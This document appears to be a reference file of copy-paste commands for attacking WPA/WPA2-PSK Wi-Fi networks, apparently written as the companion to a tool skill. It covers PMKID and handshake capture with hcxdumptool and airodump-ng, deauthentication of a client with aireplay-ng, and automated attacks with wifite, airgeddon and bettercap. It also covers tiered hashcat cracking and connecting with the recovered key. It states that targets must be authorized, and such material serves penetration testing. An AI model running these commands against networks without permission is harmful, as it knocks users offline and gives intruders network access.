# WPA/WPA2-PSK Command Arsenal — `godmode-wpa2-psk`

Exhaustive, copy-paste capture→convert→crack set. Authorized/owned-lab targets only; attack only sanctioned SSIDs; never broadcast-deauth third parties. `SKILL.md` holds the curated subset — this is the long tail. Flag names for `hcxdumptool`/`hcxtools` change between releases; always confirm with `--help` / `man`.

Legend: `wlan0` = managed iface, `wlan0mon` = monitor iface, `<BSSID>` = AP MAC, `<CH>` = channel, `<CLIENT>` = station MAC.

---

## 1. Lock the target & read PMF/clients

```bash
# lock channel + BSSID; lower table = associated clients; note the MFP column
sudo airodump-ng -c <CH> --bssid <BSSID> -w cap wlan0mon
# log to all formats for offline triage
sudo airodump-ng -c <CH> --bssid <BSSID> -w cap --output-format pcap,csv,netxml wlan0mon
# Wireshark/tshark PMF check (do NOT rely on deauth if MFPR=1)
tshark -r cap-01.cap -Y "wlan.rsn.capabilities" -T fields -e wlan.rsn.capabilities.mfpc -e wlan.rsn.capabilities.mfpr
```

## 2. Client-less PMKID (hcxdumptool 6.3+ / 7.x + hcxtools)

```bash
# hcxdumptool 6.3+ (current: 7.x) takes the plain interface and sets monitor mode, channel and
# MAC itself: do NOT run airmon-ng first; stop NetworkManager / wpa_supplicant on that card.
# 6.3.0 removed --do_rcascan, --enable_status, --filterlist_ap/--filtermode, --gpsd/--nmea and -o.
# Scope is now a Berkeley Packet Filter: --bpfc compiles it, --bpf loads it. Channels carry a band
# letter (a = 2.4 GHz, b = 5 GHz, c = 6 GHz): 6a, 36b. Confirm with `hcxdumptool -h` on your build.

# survey (radio channel assessment): what is in range, no attack
sudo hcxdumptool -i wlan0 --rcascan=active --rds=1 -F

# SCOPE DISCIPLINE: compile a BPF for the in-scope BSSID (lowercase hex, no colons)
hcxdumptool --bpfc="wlan addr1 112233445566 or wlan addr2 112233445566 or wlan addr3 112233445566 or type mgt subtype probereq" > scope.bpf
# without --bpf the tool attacks every AP it hears and warns "BPF is unset"

# capture PMKID + handshakes on the target channel, live status display
sudo hcxdumptool -i wlan0 -c 6a --rds=1 --bpf=scope.bpf -w dump.pcapng
#   --disable_disassociation  no disassociation frames (passive handshake only)
#   --proberesponsetx=0       do not answer probe requests
```

## 3. Convert & filter (hcxtools)

```bash
# convert PMKID (line type 01) + EAPOL (type 02) to hashcat 22000
hcxpcapngtool -o hash.hc22000 dump.pcapng
# rescue marginal EAPOL captures (replay-counter / nonce mismatches)
hcxpcapngtool --nonce-error-corrections=8 -o hash.hc22000 dump.pcapng
# also emit an ESSID wordlist (-E) and a legacy JtR file (--john)
hcxpcapngtool -o hash.hc22000 -E essids.txt --john=hash.john dump.pcapng

# isolate a single target from a mixed capture
hcxhashtool -i hash.hc22000 --essid "TargetNet"     -o target.hc22000
hcxhashtool -i hash.hc22000 --mac-ap <BSSID>        -o target.hc22000
hcxhashtool -i hash.hc22000 --authorized            -o target.hc22000   # best-quality pairs only
hcxhashtool -i hash.hc22000 --info=stdout                                 # inventory what you captured
```

## 4. 4-way handshake capture (aircrack-ng)

```bash
sudo airodump-ng -c <CH> --bssid <BSSID> -w cap wlan0mon          # keep running
# PASSIVE: wait for (re)connect -> top-right "WPA handshake: <BSSID>"
# ACTIVE (permission required): nudge ONE client — never broadcast
sudo aireplay-ng --deauth 1 -a <BSSID> -c <CLIENT> wlan0mon
# validate on-site before leaving
aircrack-ng cap-01.cap
tshark -r cap-01.cap -Y "eapol" -T fields -e wlan.sa -e wlan.da -e eapol.type   # want M1-M4 / M2+M3
# strip a pcap down to one handshake for a clean hash
wpaclean clean.cap cap-01.cap && hcxpcapngtool -o hash.hc22000 clean.cap
```

## 5. One-shot automation

```bash
# wifite2 (kimocoder fork)
sudo wifite -i wlan0mon --kill                 # auto monitor + kill interferers
sudo wifite --pmkid --dict rockyou.txt         # client-less PMKID only
sudo wifite --wpa -5 --dict rockyou.txt        # WPA/WPA2, include 5 GHz
sudo wifite -b <BSSID> --skip-crack            # capture only, crack offline later
sudo wifite --crack --dict rockyou.txt         # crack previously captured handshakes

# airgeddon (menu-driven; handshake tools + evil-twin + WPS wrappers)
sudo airgeddon                                 # select iface -> monitor -> "Handshake/PMKID tools" menu

# bettercap (scriptable)
sudo bettercap -iface wlan0 -eval \
  "wifi.recon on; set wifi.handshakes.file hs.pcap; set wifi.handshakes.aggregate false; wifi.assoc <BSSID>"
```

## 6. Offline cracking (hashcat -m 22000) — tiered

```bash
hashcat -b -m 22000                                        # benchmark the rig first

# Tier 1 — vendor-default / structured PSKs (fall in seconds-minutes)
hashcat -m 22000 -a 3 target.hc22000 ?d?d?d?d?d?d?d?d      # 8-digit (defaults / phone numbers)
hashcat -m 22000 -a 3 target.hc22000 ?d?d?d?d?d?d?d?d?d?d  # 10-digit
hashcat -m 22000 -a 3 target.hc22000 ?h?h?h?h?h?h?h?h      # 8 hex (common WPA defaults)
#   build vendor masks with maskprocessor, e.g. 10-char upper+digit:
mp64 ?u?u?u?u?d?d?d?d?d?d | hashcat -m 22000 target.hc22000

# Tier 2 — rockyou + rules (biggest win for human passwords)
hashcat -m 22000 target.hc22000 rockyou.txt -r rules/best66.rule   # best64 was renamed to best66
hashcat -m 22000 target.hc22000 rockyou.txt -r rules/dive.rule

# Tier 3 — targeted / OSINT wordlists (in scope only)
cewl -d 2 -m 5 -w site.words https://authorized-target.example   # scrape authorized site for words
cupp -i                                                           # interactive profile wordlist
hashcat -m 22000 target.hc22000 site.words -r rules/OneRuleToRuleThemAll.rule

# Tier 4 — heavy rules / big lists (time & GPU permitting)
hashcat -m 22000 target.hc22000 crackstation.txt -r rules/clem9669_large.rule -w 3

# Tier 5 — hybrid (word + appended structure)
hashcat -m 22000 -a 6 target.hc22000 rockyou.txt '?d?d?d?s'       # word2024!, etc.
hashcat -m 22000 -a 7 target.hc22000 '?d?d?d?d' rockyou.txt       # 2024word

# management
hashcat -m 22000 target.hc22000 rockyou.txt -r rules/best66.rule -w 3 --status --status-timer=10
hashcat -m 22000 target.hc22000 --show                           # recovered keys
hashcat -m 22000 target.hc22000 --restore                        # resume interrupted session
```

Notes:
- `-O` (optimized kernels) runs faster but **caps candidate length** (often 27/31) — don't silently skip long passphrases.
- WPA key length is **8–63 chars**, so pure brute above ~9–10 chars is hopeless; masks only pay off with known structure.
- `kwprocessor` (keyboard-walk generator) is useful for `qwerty`-style patterns: `kwp basechars/full.base keymaps/en-us.keymap routes/2-to-16-max-3-direction-changes.route | hashcat -m 22000 target.hc22000`.

## 7. aircrack-ng CPU fallback (no GPU)

```bash
aircrack-ng -w rockyou.txt -b <BSSID> cap-01.cap            # slower; no native PMKID speed
aircrack-ng -w - -b <BSSID> cap-01.cap   # read candidates from stdin (pipe a rule/generator)
```

## 8. Proving impact (safe, non-destructive)

```bash
# recovered PSK -> authorized connect (document, then disconnect; do not pivot beyond scope)
nmcli dev wifi connect "TargetNet" password "<RECOVERED_PSK>"
ip a; ping -c1 <authorized-internal-gateway>                 # minimal reachability proof
nmcli con down "TargetNet"                                   # leave no rogue association
```
